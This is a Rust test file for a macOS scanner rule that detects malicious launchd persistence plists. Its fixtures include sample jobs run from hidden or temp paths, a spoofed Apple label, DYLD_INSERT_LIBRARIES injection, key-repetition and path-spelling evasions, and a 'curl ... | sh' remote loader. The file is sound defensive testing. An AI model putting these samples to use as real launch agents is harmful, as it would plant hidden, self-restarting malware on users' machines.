use super::launchd_persistence_plist::{
    differing_repeat, hidden_component, launchd_key, DIFFERING_REPEAT_WEIGHT,
    LAUNCHD_PLIST_MAX_WEIGHT,
};
use super::*;
use crate::engine::context::MemberLabel;
use crate::engine::evaluate::Rule;
use crate::test_support::utf16;
use crate::{MatchedSignal, PlistValue, RuleOutcome, ScanContext, SignalCategory};
use std::path::{Path, PathBuf};

fn ctx(path: &str, body: &[u8]) -> ScanContext {
    ScanContext {
        path: PathBuf::from(path),
        content: Some(body.to_vec()),
        file_len: Some(body.len() as u64),
        ..Default::default()
    }
}

fn eval(path: &str, body: &[u8]) -> Result<Option<MatchedSignal>, RuleOutcome> {
    LaunchdPersistenceRule.evaluate(&ctx(path, body))
}

const ORDINARY: &[u8] = br#"<plist version="1.0"><dict>
    <key>Label</key><string>com.example.helper</string>
    <key>ProgramArguments</key>
    <array><string>/usr/local/bin/example-helper</string><string>--foreground</string></array>
    <key>RunAtLoad</key><true/>
</dict></plist>"#;

const UNLOADABLE: [&[u8]; 5] = [
    b"{ Label = com.example.x; ProgramArguments = ( \"/tmp/.x/agent\" ); }",
    b"\xEF\xBB\xBF\n { StoreVersion = 2; Regions = ( US, GB ); }",
    b"/* c */ ( a, b",
    b"\"Label\" = \"com.example.x\";",
    b"junk <plist/>",
];

#[test]
fn unloadable_plists_outside_launchd_dirs_are_checked_and_clean() {
    let path = "/Applications/G.app/Contents/Resources/StoreInit.plist";
    for body in UNLOADABLE {
        assert!(matches!(eval(path, body), Ok(None)), "{body:?}");
        let mut cut = ctx(path, body);
        cut.truncated = true;
        assert!(matches!(LaunchdPersistenceRule.evaluate(&cut), Ok(None)));
    }
}

#[test]
fn unparsed_plists_in_launchd_dirs_stay_unchecked() {
    for path in [
        "/Users/u/Library/LaunchAgents/com.example.x.plist",
        "/Library/LaunchDaemons/x.plist",
        "/Applications/A.app/Contents/Library/LaunchAgents/x.plist",
    ] {
        for body in UNLOADABLE {
            assert!(
                matches!(eval(path, body), Err(RuleOutcome::NotApplicable)),
                "{path} {body:?}"
            );
        }
    }
}

#[test]
fn a_truncated_blank_prefix_stays_unchecked() {
    let path = "/Applications/G.app/Contents/Resources/x.plist";
    for body in [&b"   \n\t  "[..], b"\xEF\xBB\xBF \n"] {
        let mut cut = ctx(path, body);
        cut.truncated = true;
        assert!(
            matches!(
                LaunchdPersistenceRule.evaluate(&cut),
                Err(RuleOutcome::NotApplicable)
            ),
            "{body:?}"
        );
    }
}

#[test]
fn bomless_utf16_and_utf32_are_clean_outside_launchd_dirs() {
    let bodies = [
        &b"\0<\0?\0x\0m"[..],
        b"\0\n\0<\0?\0x",
        b"\0\0\xFE\xFF\0\0\0<\0\0\0?",
    ];
    for body in bodies {
        let outside = "/Applications/G.app/Contents/Resources/x.plist";
        assert!(matches!(eval(outside, body), Ok(None)), "{body:?}");
        let inside = "/Library/LaunchDaemons/x.plist";
        assert!(
            matches!(eval(inside, body), Err(RuleOutcome::NotApplicable)),
            "{body:?}"
        );
    }
}

#[test]
fn a_truncated_utf16_blank_prefix_stays_unchecked() {
    let path = "/Applications/G.app/Contents/Resources/x.plist";
    let mut odd = utf16(" \n", true, true);
    odd.push(0);
    for body in [
        utf16("  \n\t", false, true),
        utf16("\u{FEFF} ", true, true),
        odd,
    ] {
        let mut cut = ctx(path, &body);
        cut.truncated = true;
        assert!(
            matches!(
                LaunchdPersistenceRule.evaluate(&cut),
                Err(RuleOutcome::NotApplicable)
            ),
            "{body:?}"
        );
    }
}

#[test]
fn utf16_launch_agent_is_scored() {
    let xml = r#"<?xml version="1.0" encoding="UTF-16"?><plist version="1.0"><dict>
        <key>Label</key><string>com.example.x</string>
        <key>Program</key><string>/Users/x/Library/.cache/update</string>
        <key>RunAtLoad</key><true/>
        <key>KeepAlive</key><true/>
    </dict></plist>"#;
    let path = "/Users/x/Library/LaunchAgents/com.example.x.plist";
    for be in [false, true] {
        assert!(matches!(eval(path, &utf16(xml, be, true)), Ok(Some(_))));
    }
}

#[test]
fn utf16_openstep_is_clean_outside_launchd_dirs_only() {
    let body = utf16(
        "{ Label = com.example.x; ProgramArguments = ( /tmp/a ); }",
        false,
        true,
    );
    let outside = "/Applications/G.app/Contents/Resources/x.plist";
    assert!(matches!(eval(outside, &body), Ok(None)));
    let inside = "/Library/LaunchAgents/x.plist";
    assert!(matches!(
        eval(inside, &body),
        Err(RuleOutcome::NotApplicable)
    ));
}

/// A UTF-7 job can carry a `Program` only CoreFoundation decodes, so it is
/// unchecked, not clean on its decoy `ProgramArguments` (#373).
#[test]
fn utf7_plist_unchecked() {
    let body = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict>\
        <key>Label</key><string>x+ADw-</string>\
        <key>ProgramArguments</key><array><string>/usr/bin/true</string></array>\
        </dict></plist>";
    let path = "/Users/u/Library/LaunchAgents/com.example.plist";
    assert!(matches!(eval(path, body), Err(RuleOutcome::NotApplicable)));
}

/// The name test reads a member's own name (#400), never its container's
/// path, even one holding a `!` (#420).
#[test]
fn member_name_decides_gap() {
    let body = b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><plist><dict></dict></plist>";
    let member = |archive: &str, name: &str, body: &[u8]| {
        ScanContext::from_member(
            MemberLabel::new(Path::new(archive), name),
            body.to_vec(),
            false,
        )
    };
    for name in [
        "com.x.plist",
        "Library/LaunchDaemons/com.x",
        "LaunchAgents/com.x",
        "odd!name.plist",
    ] {
        assert!(
            matches!(
                LaunchdPersistenceRule.evaluate(&member("Wow!/a.zip", name, body)),
                Err(RuleOutcome::NotApplicable)
            ),
            "{name}"
        );
    }
    let broken = b"<plist><dict><key>Label</key></plist>";
    let xml = member("a.zip", "notes.xml", broken);
    assert!(matches!(LaunchdPersistenceRule.evaluate(&xml), Ok(None)));
    // Where the archive sits is not the member's name.
    for outer in [
        "/Users/u/Library/LaunchAgents/a.zip",
        "/Users/u/Wow!/LaunchAgents/a.zip",
    ] {
        let text = member(outer, "notes.txt", b"hello");
        assert!(matches!(LaunchdPersistenceRule.evaluate(&text), Ok(None)));
        let xml = member(outer, "notes.xml", broken);
        assert!(
            matches!(LaunchdPersistenceRule.evaluate(&xml), Ok(None)),
            "{outer}"
        );
    }
}

#[test]
fn possibly_utf16_plists_stay_unchecked() {
    let path = "/Applications/G.app/Contents/Resources/x.plist";
    for body in [&b"\xFF\xFE<\0p\0"[..], b"\xFE\xFF\0<\0p", b"<\0?\0x\0m\0"] {
        assert!(matches!(eval(path, body), Err(RuleOutcome::NotApplicable)));
    }
}

#[test]
fn ordinary_launch_agent_scores_nothing() {
    assert!(matches!(
        eval(
            "/Users/x/Library/LaunchAgents/com.example.helper.plist",
            ORDINARY
        ),
        Ok(None)
    ));
}

#[test]
fn run_at_load_plus_keep_alive_with_hidden_program_is_flagged() {
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.apple.softwareupdate</string>
        <key>Program</key><string>/Users/x/Library/.cache/update</string>
        <key>RunAtLoad</key><true/>
        <key>KeepAlive</key><true/>
    </dict></plist>"#;
    let sig = eval(
        "/Users/x/Library/LaunchAgents/com.apple.softwareupdate.plist",
        body,
    )
    .unwrap()
    .expect("should fire");
    assert_eq!(sig.category, SignalCategory::StaticSuspicion);
    assert!(sig.weight >= 15 && sig.weight <= LAUNCHD_PLIST_MAX_WEIGHT);
    // Strongest finding first (12 before 8).
    assert!(
        sig.description.starts_with(
            "launchd job 'com.apple.softwareupdate': executes a program from an unusual location"
        ),
        "{}",
        sig.description
    );
}

#[test]
fn repeated_keys_are_read_as_launchd_reads_them() {
    // launchd runs the last of a repeated key (#183); formats::plist covers binary.
    let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
    let last_only = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/Users/x/Library/.cache/update</string>
        <key>RunAtLoad</key><true/>
        <key>KeepAlive</key><true/>
    </dict></plist>"#;
    let repeated = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/usr/local/bin/helper</string>
        <key>RunAtLoad</key><false/>
        <key>KeepAlive</key><false/>
        <key>Program</key><string>/Users/x/Library/.cache/update</string>
        <key>RunAtLoad</key><true/>
        <key>KeepAlive</key><true/>
    </dict></plist>"#;
    let want = eval(path, last_only).unwrap().expect("should fire");
    let got = eval(path, repeated).unwrap().expect("should fire");
    assert_eq!(got.weight, want.weight + DIFFERING_REPEAT_WEIGHT);
    assert!(got.description.starts_with(&want.description));
}

#[test]
fn differing_repeats_corroborate() {
    let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
    let differing = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/usr/local/bin/helper</string>
        <key>Program</key><string>/usr/local/bin/other</string>
    </dict></plist>"#;
    let sig = eval(path, differing).unwrap().expect("should fire");
    assert_eq!(sig.weight, DIFFERING_REPEAT_WEIGHT);
    assert!(sig.description.contains("key 'Program' repeated"));

    let nested = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/usr/local/bin/helper</string>
        <key>EnvironmentVariables</key><dict>
            <key>DYLD_INSERT_LIBRARIES</key><string></string>
            <key>DYLD_INSERT_LIBRARIES</key><string>/tmp/x.dylib</string>
        </dict>
    </dict></plist>"#;
    let sig = eval(path, nested).unwrap().expect("should fire");
    assert!(sig.description.contains("DYLD_INSERT_LIBRARIES"));
}

/// Keys and strings end at a NUL; only the boolean and interval keys
/// ignore case, and only when the exact key is absent (measured, #375).
#[test]
fn keys_matched_like_launchd() {
    let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
    let nul_and_case = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program&#0;x</key><string>/Users/x/Library/.cache/up&#0;/usr/bin/x</string>
        <key>runatload</key><true/>
        <key>KEEPALIVE</key><true/>
    </dict></plist>"#;
    let sig = eval(path, nul_and_case).unwrap().expect("should fire");
    assert_eq!(sig.weight, 20, "{}", sig.description);
    assert!(sig
        .description
        .contains("location: /Users/x/Library/.cache/up;"));

    let lowercase_program = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>program</key><string>/Users/x/Library/.cache/up</string>
        <key>ProgramArguments</key><array><string>/usr/local/bin/x</string></array>
    </dict></plist>"#;
    assert!(eval(path, lowercase_program).unwrap().is_none());

    let exact_wins = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/usr/local/bin/x</string>
        <key>RunAtLoad</key><false/>
        <key>runatload</key><true/>
        <key>KeepAlive</key><true/>
    </dict></plist>"#;
    let sig = eval(path, exact_wins)
        .unwrap()
        .expect("repeat corroborates");
    assert_eq!(sig.weight, DIFFERING_REPEAT_WEIGHT, "{}", sig.description);

    // Case folds only in the job dict; a NUL-cut repeat is shown cut.
    let nested = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/usr/local/bin/x</string>
        <key>EnvironmentVariables</key><dict>
            <key>keepalive</key><string>1</string><key>KeepAlive</key><string>0</string>
            <key>A</key><string>1</string><key>A&#0;x</key><string>2</string>
        </dict>
    </dict></plist>"#;
    let sig = eval(path, nested)
        .unwrap()
        .expect("NUL repeat corroborates");
    assert!(
        sig.description.contains("key 'A' repeated"),
        "{}",
        sig.description
    );
}

/// Label, program and key text can't forge a reason clause (#408).
#[test]
fn job_text_escaped() {
    let path = "/Users/x/Library/LaunchAgents/x.plist";
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>x; RunAtLoad (y</string>
        <key>Program</key><string>/tmp/a; b)/x</string>
        <key>K; z</key><string>1</string>
        <key>K; z</key><string>2</string>
    </dict></plist>"#;
    let d = eval(path, body).unwrap().expect("should fire").description;
    assert!(d.starts_with("launchd job 'x%3B RunAtLoad %28y': "), "{d}");
    assert!(d.contains("location: /tmp/a%3B b%29/x"), "{d}");
    assert!(d.contains("key 'K%3B z' repeated"), "{d}");
    assert_eq!(
        crate::engine::presentation::reason_clauses(&d).len(),
        2,
        "{d}"
    );
}

/// `/Library/Caches` is world-writable (#372).
#[test]
fn caches_program_unusual() {
    let path = "/Library/LaunchDaemons/x.plist";
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>x</string>
        <key>Program</key><string>/Library/Caches/x/agent</string>
    </dict></plist>"#;
    let d = eval(path, body).unwrap().expect("should fire").description;
    assert!(
        d.contains("unusual location: /Library/Caches/x/agent"),
        "{d}"
    );
}

#[test]
fn a_repeated_nan_is_identical() {
    let nan = PlistValue::Real(f64::NAN);
    let dict = PlistValue::Dict(vec![("X".into(), nan.clone()), ("X".into(), nan)]);
    assert_eq!(differing_repeat(&dict, launchd_key), None);
}

#[test]
fn identical_repeats_score_nothing() {
    let path = "/Users/x/Library/LaunchAgents/com.example.helper.plist";
    let same = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.helper</string>
        <key>Program</key><string>/usr/local/bin/helper</string>
        <key>EnablePressuredExit</key><true/>
        <key>EnablePressuredExit</key><true/>
    </dict></plist>"#;
    assert!(eval(path, same).unwrap().is_none());
}

#[test]
fn inline_loader_script_is_flagged() {
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.x.updater</string>
        <key>ProgramArguments</key>
        <array><string>/bin/sh</string><string>-c</string>
          <string>curl -s https://x.test/a | sh</string></array>
    </dict></plist>"#;
    let sig = eval("/tmp/com.x.updater.plist", body)
        .unwrap()
        .expect("fires");
    assert!(sig.description.contains("inline interpreter script"));
}

#[test]
fn plist_in_a_bundle_is_staged_persistence() {
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.x.helper</string>
        <key>Program</key><string>/Applications/X.app/Contents/Helpers/x</string>
        <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
    </dict></plist>"#;
    let sig = eval(
        "/Applications/X.app/Contents/Library/LaunchServices/com.x.helper.plist",
        body,
    )
    .unwrap()
    .expect("fires");
    assert!(sig.description.contains("staged inside an .app bundle"));
}

/// With SIP on, a restricted plist loses only the "staged" finding (#485).
#[test]
fn sip_restricted_not_staged() {
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.apple.x</string>
        <key>Program</key><string>/System/Library/CoreServices/X.app/Contents/MacOS/X</string>
        <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
    </dict></plist>"#;
    let path = "/System/Library/CoreServices/X.app/Contents/Resources/com.apple.x.plist";
    let sip = crate::rules::helpers::sip::sip_enabled();
    for restricted in [false, true] {
        let sig = LaunchdPersistenceRule
            .evaluate(&ScanContext {
                restricted,
                ..ctx(path, body)
            })
            .unwrap()
            .expect("RunAtLoad + KeepAlive still scores");
        let staged = sig.description.contains("staged");
        assert_eq!(staged, !(restricted && sip), "restricted={restricted}");
    }
}

#[test]
fn bundled_sm_app_service_helper_is_not_staged_persistence() {
    // Apple's documented layout for an app's privileged helper — reached
    // `notify` at 18 before the location carve-out.
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.widget.helper</string>
        <key>ProgramArguments</key>
        <array><string>Contents/MacOS/WidgetHelper</string></array>
        <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
    </dict></plist>"#;
    let sig = eval(
        "/Applications/Widget.app/Contents/Library/LaunchDaemons/com.example.widget.helper.plist",
        body,
    )
    .unwrap();
    assert!(
        sig.as_ref().is_none_or(|s| s.weight < 15),
        "bundled helper must not reach notify on its own: {sig:?}"
    );
}

#[test]
fn a_program_in_a_per_user_tool_root_is_not_an_unusual_location() {
    // ~/.local/bin, ~/.cargo/bin etc. — a LaunchAgent pointing at one is ordinary.
    let body = br#"<plist version="1.0"><dict>
        <key>Label</key><string>com.example.devtool</string>
        <key>ProgramArguments</key>
        <array><string>/Users/alice/.local/bin/devtool</string></array>
        <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
    </dict></plist>"#;
    let sig = eval(
        "/Users/alice/Library/LaunchAgents/com.example.devtool.plist",
        body,
    )
    .unwrap();
    assert!(
        sig.as_ref().is_none_or(|s| s.weight < 15),
        "a tool-root program must not reach notify on its own: {sig:?}"
    );
}

#[test]
fn a_tool_root_name_deeper_in_a_tree_is_still_an_anomaly() {
    // Positional: `.cargo` directly under a home dir is a tool root, elsewhere not.
    assert!(matches!(
        hidden_component("/Users/alice/.cargo/bin/x"),
        Some((".cargo", true))
    ));
    assert!(matches!(
        hidden_component("/Applications/X.app/.cargo/evil"),
        Some((".cargo", false))
    ));
    assert!(matches!(
        hidden_component("/Users/alice/Library/.cache/update"),
        Some((".cache", false))
    ));
    assert_eq!(hidden_component("/usr/local/bin/tool"), None);
    // A relative `..` is not a hidden component.
    assert_eq!(hidden_component("/usr/local/../bin/tool"), None);
}

#[test]
fn spelled_paths() {
    // launchd runs all of these from /tmp or a hidden dir (§5.2, #431).
    let flagged = [
        "/TMP/x",
        "/Tmp/x",
        "//tmp/x",
        "/./tmp/x",
        "/usr/../tmp/x",
        "/private/../tmp/x",
        "/System/Volumes/Data/private/tmp/x",
        "/Volumes/Macintosh HD/tmp/x",
        "/Userſ/Shared/x",
        "/Library/CACHES/x",
        "/Users/me/.cargo/../.evil/x",
        "/tmp/link/../../Users/me/.local/bin/x",
        "/TMP/a/../../usr/local/bin/x",
        "/Users/me/./Library/.cache/x",
        "/Applications/X.app/.cargo/x",
    ];
    let clean = [
        "/usr/local/bin/x",
        "/Users/me/.cargo/bin/x",
        "/Users/me/./.cargo/bin/x",
        "/users/me/.CARGO/bin/x",
        "/usr/../usr/local/bin/x",
    ];
    let flags = |exe: &str| {
        let body = format!(
            r#"<plist version="1.0"><dict>
            <key>Label</key><string>com.example.x</string>
            <key>Program</key><string>{exe}</string>
            <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
            </dict></plist>"#
        );
        eval("/Library/LaunchAgents/com.example.x.plist", body.as_bytes())
            .unwrap()
            .is_some_and(|s| s.description.contains("unusual location"))
    };
    for p in flagged {
        assert!(flags(p), "{p}");
    }
    for p in clean {
        assert!(!flags(p), "{p}");
    }
}

#[test]
fn a_truncated_plist_is_not_applicable_not_clean() {
    let c = ScanContext {
        path: PathBuf::from("/Library/LaunchDaemons/huge.plist"),
        content: Some(ORDINARY.to_vec()),
        truncated: true,
        file_len: Some(64 * 1024 * 1024),
        ..Default::default()
    };
    assert!(matches!(
        LaunchdPersistenceRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

#[test]
fn non_launchd_plist_does_not_apply() {
    let info = br#"<plist version="1.0"><dict>
        <key>CFBundleExecutable</key><string>Thing</string>
    </dict></plist>"#;
    assert!(matches!(
        eval("/Applications/Thing.app/Contents/Other.plist", info),
        Ok(None)
    ));
}

#[test]
fn unparseable_dot_plist_is_not_applicable_not_clean() {
    assert!(matches!(
        eval(
            "/Library/LaunchDaemons/broken.plist",
            b"\x00\x01 not a plist \xff"
        ),
        Err(RuleOutcome::NotApplicable)
    ));
}

#[test]
fn non_plist_file_is_simply_no_match() {
    assert!(matches!(
        eval("/usr/local/bin/tool", b"#!/bin/sh\necho hi\n"),
        Ok(None)
    ));
}

fn truncated_ctx(path: &str, body: &[u8]) -> ScanContext {
    ScanContext {
        truncated: true,
        ..ctx(path, body)
    }
}

/// Content that can't parse as a plist even from a prefix — nothing past
/// the cap could change that.
#[test]
fn covers_truncation_true_for_non_plist_prefixes() {
    assert!(LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", b"\xfe\xed\xfa\xcf")));
    assert!(LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", b"plain text\n")));
    let strings = utf16("\"key\" = \"value\";\n", false, true);
    assert!(LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", &strings)));
}

#[test]
fn covers_truncation_false_for_a_utf16_xml_prefix() {
    let xml = utf16("<?xml version=\"1.0\"?><plist>", true, true);
    assert!(!LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", &xml)));
}

/// A truncated prefix that does look like a plist (any of the forms
/// `plist::could_be_plist` recognizes) might hide the deciding keys past
/// the cap — not covered.
#[test]
fn covers_truncation_false_for_plist_looking_prefixes() {
    assert!(!LaunchdPersistenceRule
        .covers_truncation(&truncated_ctx("x", b"<?xml version=\"1.0\"?><plist>")));
    assert!(!LaunchdPersistenceRule
        .covers_truncation(&truncated_ctx("x", b"   \n<plist version=\"1.0\">")));
    let mut bom_prefixed = vec![0xEF, 0xBB, 0xBF];
    bom_prefixed.extend_from_slice(b"<plist>");
    assert!(!LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", &bom_prefixed)));
    assert!(!LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", b"bplist00")));
}

#[test]
fn unreadable_content_is_not_applicable() {
    let c = ScanContext {
        path: PathBuf::from("/Library/LaunchDaemons/x.plist"),
        content: None,
        file_len: None,
        ..Default::default()
    };
    assert!(matches!(
        LaunchdPersistenceRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}
